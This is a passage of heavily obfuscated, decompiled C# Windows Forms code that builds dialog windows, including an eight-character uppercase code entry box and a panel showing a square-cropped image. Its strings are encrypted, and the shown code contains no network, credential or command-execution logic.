									if (c >= 'A')
									{
										num11 = -1491885921;
										num19 = num11;
									}
									else
									{
										num11 = -1081864074;
										num19 = num11;
									}
									continue;
								}
								case 5u:
									stringBuilder.Length = 8;
									num11 = (int)(num12 * 1557308672) ^ -801157236;
									continue;
								case 2u:
									num11 = ((int)num12 * -601969284) ^ 0x74B99775;
									continue;
								case 20u:
								{
									int num30;
									if (num16 >= text4.Length)
									{
										num11 = -1020522077;
										num30 = num11;
									}
									else
									{
										num11 = -830151512;
										num30 = num11;
									}
									continue;
								}
								case 12u:
									stringBuilder.Append(c);
									num11 = -1251694632;
									continue;
								case 4u:
								{
									int num23;
									int num24;
									if (num15 < 0)
									{
										num23 = -1916467464;
										num24 = num23;
									}
									else
									{
										num23 = -1715286280;
										num24 = num23;
									}
									num11 = num23 ^ (int)(num12 * 935703891);
									continue;
								}
								case 14u:
									c = '2';
									num11 = -368697734;
									continue;
								case 22u:
									num16++;
									num11 = -2036198523;
									continue;
								case 26u:
								{
									int num20;
									if (c >= '2')
									{
										num11 = -356200117;
										num20 = num11;
									}
									else
									{
										num11 = -1251694632;
										num20 = num11;
									}
									continue;
								}
								case 13u:
									num15 = _Fk.Text.Length;
									num11 = (int)((num12 * 1517732159) ^ 0x7A67AAB5);
									continue;
								case 19u:
								{
									int num31;
									int num32;
									if (stringBuilder.Length > 8)
									{
										num31 = -1346785781;
										num32 = num31;
									}
									else
									{
										num31 = -758440300;
										num32 = num31;
									}
									num11 = num31 ^ ((int)num12 * -1177681771);
									continue;
								}
								case 16u:
								{
									int num29;
									if (num15 <= _Fk.Text.Length)
									{
										num11 = -32383690;
										num29 = num11;
									}
									else
									{
										num11 = -1639418970;
										num29 = num11;
									}
									continue;
								}
								case 25u:
								{
									int num25;
									int num26;
									if (c == 'I')
									{
										num25 = 2139201807;
										num26 = num25;
									}
									else
									{
										num25 = 1777890784;
										num26 = num25;
									}
									num11 = num25 ^ ((int)num12 * -2023730434);
									continue;
								}
								case 0u:
								{
									char c2 = text4[num16];
									c = char.ToUpperInvariant(c2);
									num11 = -115520997;
									continue;
								}
								case 1u:
								{
									int num21;
									int num22;
									if (c <= 'Z')
									{
										num21 = -233003517;
										num22 = num21;
									}
									else
									{
										num21 = -1842280038;
										num22 = num21;
									}
									num11 = num21 ^ (int)(num12 * 1884890075);
									continue;
								}
								case 10u:
									_Fk.SelectionStart = num15;
									num11 = -1815349825;
									continue;
								case 23u:
								{
									int num17;
									int num18;
									if (c != 'O')
									{
										num17 = -658682804;
										num18 = num17;
									}
									else
									{
										num17 = -1322952821;
										num18 = num17;
									}
									num11 = num17 ^ (int)(num12 * 1700515767);
									continue;
								}
								case 18u:
									text4 = text3;
									num16 = 0;
									num11 = (int)((num12 * 1901385575) ^ 0x27E0D49A);
									continue;
								case 15u:
								{
									int num13;
									int num14;
									if (c != '0')
									{
										num13 = -1507454879;
										num14 = num13;
									}
									else
									{
										num13 = -1297546819;
										num14 = num13;
									}
									num11 = num13 ^ ((int)num12 * -439728620);
									continue;
								}
								case 17u:
									c = '3';
									num11 = -1269425424;
									continue;
								case 21u:
									return;
								}
								break;
							}
						}
					};
					num9 = 142;
					Label value = _RK(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-759748554), num7, num9, num6, 18, _XB, ContentAlignment.MiddleLeft);
					_5b.Controls.Add(value);
					num2 = 377315096;
					continue;
				}
				case 5u:
					_Fk.ForeColor = _7d;
					num2 = ((int)num3 * -624783987) ^ 0x3290E995;
					continue;
				case 32u:
					_Fk.CharacterCasing = CharacterCasing.Upper;
					_Fk.MaxLength = 8;
					num2 = (int)(num3 * 2069569100) ^ -1077136735;
					continue;
				case 26u:
					font = new Font(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1508940790), 12.5f, FontStyle.Bold);
					num2 = 1743390181;
					continue;
				case 44u:
					button = _1f(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-599020491), num - num7 - 120 - 10 - 90, num8, 90, 40, 2);
					num2 = 631282863;
					continue;
				case 27u:
				{
					int num4;
					int num5;
					if (_5b.ShowDialog(P_0) != DialogResult.OK)
					{
						num4 = -1486880064;
						num5 = num4;
					}
					else
					{
						num4 = -1278288245;
						num5 = num4;
					}
					num2 = num4 ^ ((int)num3 * -181111115);
					continue;
				}
				default:
					{
						return text;
					}
					IL_043a:
					text = text2;
					if (text.Length == 8)
					{
						num2 = 245615039;
						num10 = num2;
					}
					else
					{
						num2 = 1518815928;
						num10 = num2;
					}
					continue;
				}
				break;
			}
		}
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	public static void _li(IWin32Window P_0, string P_1)
	{
		Label label23 = default;
		int num13 = default;
		_eC eC = default;
		int num6 = default;
		Label label22 = default;
		Label label18 = default;
		int num11 = default;
		Label label20 = default;
		Font font3 = default;
		Font font = default;
		int x = default;
		int num14 = default;
		int num10 = default;
		Panel panel4 = default;
		Panel panel5 = default;
		Panel panel3 = default;
		Label label19 = default;
		Font font2 = default;
		string text = default;
		Panel panel2 = default;
		int y = default;
		Label label21 = default;
		int num16 = default;
		EventHandler eventHandler = default;
		Label label17 = default;
		Label label2 = default;
		Label label3 = default;
		Label label4 = default;
		Panel panel = default;
		Button button = default;
		Button button2 = default;
		Color foreColor = default;
		Color foreColor2 = default;
		Label label9 = default;
		Label label5 = default;
		Label label11 = default;
		Label label6 = default;
		Label label12 = default;
		int num12 = default;
		Label label13 = default;
		Label label15 = default;
		double result = default;
		Label label7 = default;
		Label label8 = default;
		string[] array2 = default;
		Label label10 = default;
		Label label16 = default;
		string[] array = default;
		Label label14 = default;
		while (true)
		{
			int num = -81515156;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ -30009142)) % 93)
				{
				case 12u:
					break;
				case 72u:
					label23.BackColor = Color.Transparent;
					label23.TextAlign = ContentAlignment.MiddleLeft;
					label23.Location = new Point(18, 25);
					label23.Size = new Size(num13 - 30, 16);
					num = (int)(num2 * 835362136) ^ -359533774;
					continue;
				case 17u:
					eC._Gk.BackColor = _Ve;
					eC._Gk.Region = new Region(_Nd(new Rectangle(0, 0, num6, 460), 12));
					eC._Gk.Paint += eC._jm;
					num = ((int)num2 * -234238149) ^ 0x5FB01FAC;
					continue;
				case 50u:
					label22.Text = _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(96984434);
					num = -638168915;
					continue;
				case 56u:
					eC._MG = _1f(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-783844461), 12 + eC._fM + 12, 12, eC._fM, 32, 6);
					eC._Gk.Controls.Add(eC._zd);
					num = -1614808473;
					continue;
				case 80u:
					label18.Text = _003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(859496962);
					num = -997546513;
					continue;
				case 77u:
					eC._NL.BackColor = eC._Kg;
					num = ((int)num2 * -1740949819) ^ 0x1F363BB7;
					continue;
				case 34u:
					label18.Location = new Point(18, 7);
					num = (int)((num2 * 375245073) ^ 0x36379755);
					continue;
				case 65u:
					num11 = 52;
					num = ((int)num2 * -795325701) ^ -2092669602;
					continue;
				case 35u:
					label20.ForeColor = _gg;
					label20.BackColor = Color.Transparent;
					num = (int)((num2 * 652200679) ^ 0x17C1F590);
					continue;
				case 27u:
					eC._fM = 132;
					num = (int)((num2 * 243519856) ^ 0x3481742A);
					continue;
				case 42u:
					font3 = new Font(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-226888411), 16f, FontStyle.Bold);
					num = -577015061;
					continue;
				case 82u:
					font = new Font(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-226888411), 9f);
					eC._NL = new Form();
					eC._NL.FormBorderStyle = FormBorderStyle.None;
					num = -2109823218;
					continue;
				case 30u:
					x = num14 + num6 + 20;
					num10 = num13 - num6 - 20;
					num = (int)((num2 * 1616788090) ^ 0x40DF019C);
					continue;
				case 45u:
					eC._NL.Controls.Add(panel4);
					num = (int)((num2 * 909080334) ^ 0x4FEFAF73);
					continue;
				case 57u:
					panel5 = new Panel();
					panel5.Location = new Point(num14 - 14, 32);
					num = (int)((num2 * 2055733791) ^ 0x9465180);
					continue;
				case 31u:
					panel3.Location = new Point(0, 12);
					panel3.Size = new Size(3, 24);
					num = ((int)num2 * -1823018199) ^ -1177460660;
					continue;
				case 2u:
					label19.TextAlign = ContentAlignment.MiddleLeft;
					num = (int)(num2 * 544148416) ^ -1756669634;
					continue;
				case 68u:
					eC._Zj = P_1;
					num = (int)(num2 * 474486985) ^ -1469092815;
					continue;
				case 20u:
					font2 = new Font(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-808905496), 9.5f);
					num = -255043337;
					continue;
				case 92u:
					label19 = new Label();
					num = (int)((num2 * 1103468916) ^ 0x2A5FCE48);
					continue;
				case 74u:
					text = _2m._oL(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-799910196), "");
					num = -214662046;
					continue;
				case 49u:
					panel2.BackColor = _QC;
					panel2.Region = new Region(_Nd(new Rectangle(0, 0, num13, 64), 10));
					num = ((int)num2 * -148249522) ^ 0x386F63F9;
					continue;
				case 24u:
					eC._Rh.BackColor = _2G;
					num = ((int)num2 * -240538915) ^ -273373787;
					continue;
				case 10u:
					y = 96 + num11;
					num = ((int)num2 * -671825093) ^ 0x12E0C713;
					continue;
				case 75u:
					num6 = 300;
					num = (int)(num2 * 755891922) ^ -1444685464;
					continue;
				case 76u:
					label23.ForeColor = _FC;
					num = ((int)num2 * -1530229056) ^ 0x2B34B388;
					continue;
				case 79u:
					eC._ZB = ColorTranslator.FromHtml(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(1181100066));
					num = -864417078;
					continue;
				case 1u:
					label18.Font = new Font(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1508940790), 9.5f, FontStyle.Bold);
					label18.ForeColor = _gg;
					num = -2114194601;
					continue;
				case 83u:
					panel2.Size = new Size(num13, 64);
					num = ((int)num2 * -1100970063) ^ 0x57980CB0;
					continue;
				case 32u:
					eC._Rh = new Panel();
					num = (int)((num2 * 1454776786) ^ 0x49641954);
					continue;
				case 25u:
					panel5.Size = new Size(4, 20);
					panel5.BackColor = _3c;
					num = ((int)num2 * -395056003) ^ -934807318;
					continue;
				case 33u:
					eC._NL.Font = font2;
					num = ((int)num2 * -1796091100) ^ 0x2DBDF768;
					continue;
				case 54u:
					eC._NL.Controls.Add(panel5);
					num = ((int)num2 * -1076426879) ^ -1265113849;
					continue;
				case 44u:
					eC._Rh.Location = new Point(26, 45);
					num = ((int)num2 * -635110627) ^ 0x6EFFEA3F;
					continue;
				case 47u:
					panel4.BackColor = _3c;
					num = (int)(num2 * 446441514) ^ -1780482955;
					continue;
				case 41u:
					label18.Size = new Size(num13 - 30, 18);
					num = (int)(num2 * 1445991345) ^ -1334367001;
					continue;
				case 13u:
					label22.Font = font3;
					label22.ForeColor = _7d;
					num = ((int)num2 * -1790177445) ^ 0x1E21511F;
					continue;
				case 40u:
					eC._NL.KeyPreview = true;
					num = (int)((num2 * 1622652261) ^ 0x7B5D5341);
					continue;
				case 88u:
					label20.Text = _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-2005304233);
					num = -1022018957;
					continue;
				case 43u:
					label22.Location = new Point(num14, 26);
					label22.Size = new Size(num13, 30);
					num = (int)((num2 * 914791421) ^ 0x60963248);
					continue;
				case 52u:
					label18.TextAlign = ContentAlignment.MiddleLeft;
					num = ((int)num2 * -937547792) ^ 0x167D9D55;
					continue;
				case 55u:
					eC._tA = null;
					eC._3i = (byte[] array3) =>
					{
						if (array3 == null)
						{
							return (Image)null;
						}
						Image result2 = default;
						try
						{
							MemoryStream memoryStream = new MemoryStream(array3);
							try
							{
								Image image = Image.FromStream(memoryStream);
								try
								{
									int num17 = Math.Min(image.Width, image.Height);
									Bitmap bitmap = new Bitmap(num17, num17);
									Graphics graphics = Graphics.FromImage(bitmap);
									try
									{
										graphics.DrawImage(image, new Rectangle(0, 0, num17, num17), new Rectangle((image.Width - num17) / 2, (image.Height - num17) / 2, num17, num17), GraphicsUnit.Pixel);
									}
									finally
									{
										if (graphics != null)
										{
											while (true)
											{
												IL_0068:
												int num18 = 1087515535;
												while (true)
												{
													uint num19;
													switch ((num19 = (uint)(num18 ^ 0x3B09E566)) % 3)
													{
													case 0u:
														break;
													default:
														goto end_IL_006d;
													case 1u:
														goto IL_008b;
													case 2u:
														goto end_IL_006d;
													}
													goto IL_0068;
													IL_008b:
													((IDisposable)graphics).Dispose();
													num18 = ((int)num19 * -1510311708) ^ -142915200;
													continue;
													end_IL_006d:
													break;
												}
												break;
											}
										}
									}
									result2 = bitmap;
								}
								finally
								{
									if (image != null)
									{
										while (true)
										{
											IL_00ae:
											int num20 = 1422964771;
											while (true)
											{
												uint num19;
												switch ((num19 = (uint)(num20 ^ 0x3B09E566)) % 3)
												{
												case 2u:
													break;
												default:
													goto end_IL_00b3;
												case 1u:
													goto IL_00d1;
												case 0u:
													goto end_IL_00b3;
												}
												goto IL_00ae;
												IL_00d1:
												((IDisposable)image).Dispose();
												num20 = ((int)num19 * -1065066151) ^ 0x77533EE1;
												continue;
												end_IL_00b3:
												break;
											}
											break;
										}
									}
								}
							}
							finally
							{
								if (memoryStream != null)
								{
									while (true)
									{
										IL_00eb:
										int num21 = 83450999;
										while (true)
										{
											uint num19;
											switch ((num19 = (uint)(num21 ^ 0x3B09E566)) % 3)
											{
											case 0u:
												break;
											default:
												goto end_IL_00f0;
											case 1u:
												goto IL_010e;
											case 2u:
												goto end_IL_00f0;
											}
											goto IL_00eb;
											IL_010e:
											((IDisposable)memoryStream).Dispose();
											num21 = (int)((num19 * 590976351) ^ 0x3DEFA074);
											continue;
											end_IL_00f0:
											break;
										}
										break;
									}
								}
							}
						}
						catch
						{
							while (true)
							{
								IL_0126:
								int num22 = 456255576;
								while (true)
								{
									uint num19;
									switch ((num19 = (uint)(num22 ^ 0x3B09E566)) % 3)
									{
									case 2u:
										break;
									default:
										goto end_IL_012b;
									case 1u:
										goto IL_0149;
									case 0u:
										goto end_IL_012b;
									}
									goto IL_0126;
									IL_0149:
									result2 = null;
									num22 = (int)(num19 * 209229587) ^ -283147511;
									continue;
									end_IL_012b:
									break;
								}
								break;
							}
						}
						return result2;
					};
					eC._cg = null;
					num = -1850249773;
					continue;
				case 3u:
					label23.Font = new Font(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1309552890), 8.5f);
					num = -2068415560;
					continue;
				case 69u:
					label20 = new Label();
					num = (int)(num2 * 1597289476) ^ -1902213743;
					continue;
				case 91u:
					panel4 = new Panel();
					num = ((int)num2 * -419313069) ^ 0x4AA12F11;
					continue;
				case 36u:
					panel2.Controls.Add(label18);
					label23 = new Label();
					num = (int)(num2 * 2028960522) ^ -1475062394;
					continue;
				case 51u:
					label19.Size = new Size(num13 - 30, 21);
					num = (int)((num2 * 656261240) ^ 0x786399AE);
					continue;
				case 7u:
					label19.ForeColor = _2G;
					label19.BackColor = Color.Transparent;
					num = (int)(num2 * 737751703) ^ -1944743413;
					continue;
				case 85u:
					eC._zd = _1f(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-364382507), 12, 12, eC._fM, 32, 0);
					num = -1870737020;
					continue;
				case 9u:
					label21.Size = new Size(num13 - 250, 22);
					num = (int)((num2 * 91650434) ^ 0x1F278293);
					continue;
				case 59u:
					panel2.Controls.Add(label23);
					num = ((int)num2 * -564024247) ^ -962964676;
					continue;
				case 90u:
					label20.Size = new Size(250, 22);
					num = ((int)num2 * -179649842) ^ 0x3BBD24E;
					continue;
				case 26u:
					eC._X = new Font(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1508940790), 10f, FontStyle.Bold);
					num = -1392698236;
					continue;
				case 64u:
					panel4.Size = new Size(num16, 5);
					num = (int)((num2 * 1071382874) ^ 0x6AF2D396);
					continue;
				case 81u:
					eC._hl = null;
					num = (int)(num2 * 522832149) ^ -1146066771;
					continue;
				case 19u:
					eC._Hb = null;
					eC._vD = ((eC._hl == null && eC._tA != null) ? 1 : 0);
					num = -1548421715;
					continue;
				case 62u:
					num16 = 680;
					num = ((int)num2 * -2133289407) ^ 0x71F5DEEF;
					continue;
				case 37u:
					panel2.Location = new Point(num14, 84);
					num = ((int)num2 * -1484853780) ^ -2077957018;
					continue;
				case 38u:
					panel3.BackColor = _2G;
					panel2.Controls.Add(panel3);
					label18 = new Label();
					num = (int)((num2 * 1890306164) ^ 0x7DEEBF8E);
					continue;
				case 0u:
					label20.TextAlign = ContentAlignment.MiddleRight;
					label20.Location = new Point(num14 + num13 - 250, 58);
					num = (int)(num2 * 1789108062) ^ -259672193;
					continue;
				case 70u:
					eC._NL.Controls.Add(label22);
					label21 = new Label();
					label21.Text = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-683740920);
					num = -1123788226;
					continue;
				case 58u:
					label21.BackColor = Color.Transparent;
					label21.Location = new Point(num14 + 2, 58);
					num = ((int)num2 * -168073754) ^ -1905961291;
					continue;
				case 14u:
					label19.Location = new Point(18, 41);
					num = (int)((num2 * 1942182375) ^ 0x43FDC33B);
					continue;
				case 23u:
					eC._Gk.Location = new Point(num14, y);
					num = ((int)num2 * -1537083533) ^ -1529588577;
					continue;
				case 63u:
					label22 = new Label();
					num = ((int)num2 * -460649590) ^ 0xDF2F7DD;
					continue;
				case 11u:
					eC._NL.Text = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-1171359025);
					eC._NL.Width = num16;
					num = -2015114309;
					continue;
				case 53u:
					panel2 = new Panel();
					num = (int)(num2 * 1664432891) ^ -1909582087;
					continue;
				case 16u:
					panel2.Controls.Add(label19);
					num = (int)((num2 * 1963625275) ^ 0x372195AE);
					continue;
				case 8u:
					label23.Text = _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-666547653);
					num = -1106723681;
					continue;
				case 67u:
					eC._Gk.Controls.Add(eC._Rh);
					num = (int)((num2 * 1474847686) ^ 0x1611837A);
					continue;
				case 28u:
					label19.Font = new Font(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-226888411), 11f, FontStyle.Bold);
					num = -376432802;
					continue;
				case 48u:
					_2m._Il();
					num = ((int)num2 * -953925741) ^ -1116290251;
					continue;
				case 84u:
					label22.BackColor = Color.Transparent;
					num = ((int)num2 * -381191604) ^ 0x6F0A9F10;
					continue;
				case 5u:
					panel4.Location = new Point(0, 0);
					num = ((int)num2 * -1699473421) ^ -1263215898;
					continue;
				case 22u:
					label21.Font = font2;
					label21.ForeColor = _K;
					num = (int)((num2 * 1006045578) ^ 0x4231A795);
					continue;
				case 61u:
					new Font(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(1212534310), 12f, FontStyle.Bold);
					num = -343493119;
					continue;
				case 46u:
					label18.BackColor = Color.Transparent;
					num = ((int)num2 * -748813190) ^ -1792954942;
					continue;
				case 66u:
					eC._NL.StartPosition = FormStartPosition.CenterScreen;
					eC._NL.ShowInTaskbar = true;
					num = (int)((num2 * 293254974) ^ 0x38A4D15A);
					continue;
				case 86u:
					eventHandler = null;
					eC = new _eC();
					num = (int)(num2 * 652789655) ^ -896602660;
					continue;
				case 18u:
					eC._Rh.Size = new Size(eC._fM - 28, 3);
					num = (int)((num2 * 1980848158) ^ 0x5EBD605B);
					continue;
				case 78u:
					eC._Gk = new Panel();
					num = ((int)num2 * -1983362207) ^ 0x5D6B0FBA;
					continue;
				case 73u:
					label21.AutoEllipsis = false;
					num = ((int)num2 * -334494502) ^ -1049205081;
					continue;
				case 6u:
					eC._NL.Controls.Add(label20);
					num = ((int)num2 * -1321825967) ^ -1199729262;
					continue;
				case 4u:
					eC._NL.Controls.Add(panel2);
					panel3 = new Panel();
					num = ((int)num2 * -2064776652) ^ 0x254C09FC;
					continue;
				case 60u:
					num14 = 36;
					num13 = num16 - num14 * 2;
					eC._Kg = ColorTranslator.FromHtml(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(1018028773));
					num = -1019009237;
					continue;
				case 87u:
					eC._Gk.Controls.Add(eC._MG);
					num = ((int)num2 * -1755272723) ^ -495512144;
					continue;
				case 39u:
					eC._NL.Controls.Add(eC._Gk);
					num = ((int)num2 * -1856733686) ^ 0x348A620F;
					continue;
				case 71u:
					eC._NL.Controls.Add(label21);
					num = ((int)num2 * -1042720749) ^ -2083843504;
					continue;
				case 15u:
					label20.Font = new Font(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-2001397862), 10f, FontStyle.Bold);
					num = -26133760;
					continue;
				case 29u:
					eC._Gk.Size = new Size(num6, 460);
					num = ((int)num2 * -1700705856) ^ 0x67F0C406;
					continue;
				case 21u:
					label19.Text = _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-87975648);
					num = -416532928;
					continue;
				default:
				{
					eC._Dk = null;
					try
					{
						eC._cg = new PictureBox();
						eC._cg.SizeMode = PictureBoxSizeMode.Zoom;
						eC._cg.BackColor = Color.White;
						eC._cg.Location = new Point(30, 48);
						while (true)
						{
							IL_0f9d:
							int num3 = -1809714627;
							while (true)
							{
								switch ((num2 = (uint)(num3 ^ -30009142)) % 6)
								{
								case 4u:
									break;
								default:
									goto end_IL_0fa2;
								case 1u:
									eC._cg.Size = new Size(240, 240);
									num3 = ((int)num2 * -1865556056) ^ 0x7801E1FE;
									continue;
								case 0u:
									eC._Gk.Controls.Add(eC._cg);
									num3 = (int)(num2 * 1546414581) ^ -2045711239;
									continue;
								case 2u:
									eC._Dk();
									num3 = (int)((num2 * 1629289930) ^ 0x5F8E4C63);
									continue;
								case 5u:
									eC._Dk = eC._YC;
									num3 = -1258342704;
									continue;
								case 3u:
									goto end_IL_0fa2;
								}
								goto IL_0f9d;
								continue;
								end_IL_0fa2:
								break;
							}
							break;
						}
					}
					catch
					{
					}
					Label label = new Label();
					while (true)
					{
						int num4 = -482916071;
						while (true)
						{
							switch ((num2 = (uint)(num4 ^ -30009142)) % 18)
							{
							case 7u:
								break;
							case 13u:
								label.Text = _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-1154138852);
								num4 = -54349369;
								continue;
							case 4u:
								label17.BackColor = Color.Transparent;
								label17.TextAlign = ContentAlignment.MiddleCenter;
								num4 = (int)(num2 * 704564057) ^ -2060265816;
								continue;
							case 9u:
								label17.Text = _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-131270121);
								num4 = -1791728778;
								continue;
							case 6u:
								eC._Hb.ForeColor = _FC;
								num4 = (int)((num2 * 1264317031) ^ 0x5ED50628);
								continue;
							case 1u:
								eC._Hb = new Label();
								num4 = (int)(num2 * 143747569) ^ -2146999841;
								continue;
							case 10u:
								eC._Hb.Text = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(1900847828);
								eC._Hb.Font = new Font(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(-226888411), 10f, FontStyle.Bold);
								num4 = -1453281556;
								continue;
							case 15u:
								label.ForeColor = _XB;
								num4 = ((int)num2 * -478414740) ^ 0xDA04DEA;
								continue;
							case 16u:
								label.BackColor = Color.Transparent;
								num4 = (int)((num2 * 729801392) ^ 0x41B2468C);
								continue;
							case 8u:
								eC._Hb.BackColor = Color.White;
								num4 = (int)(num2 * 1305236817) ^ -263897919;
								continue;
							case 5u:
								label.Font = font;
								num4 = (int)((num2 * 924454192) ^ 0x1BC102E1);
								continue;
							case 2u:
								label17.Location = new Point(20, 312);
								label17.Size = new Size(260, 18);
								eC._Gk.Controls.Add(label17);
								num4 = ((int)num2 * -183398602) ^ 0xFEE8565;
								continue;
							case 17u:
								label.Size = new Size(260, 18);
								eC._Gk.Controls.Add(label);
								num4 = ((int)num2 * -2137272955) ^ 0x24F9D04;
								continue;
							case 12u:
								label.TextAlign = ContentAlignment.MiddleCenter;
								num4 = (int)(num2 * 908225312) ^ -1542766466;
								continue;
							case 14u:
								label.Location = new Point(20, 294);
								num4 = (int)((num2 * 1380171467) ^ 0x773F7D);
								continue;
							case 3u:
								label17 = new Label();
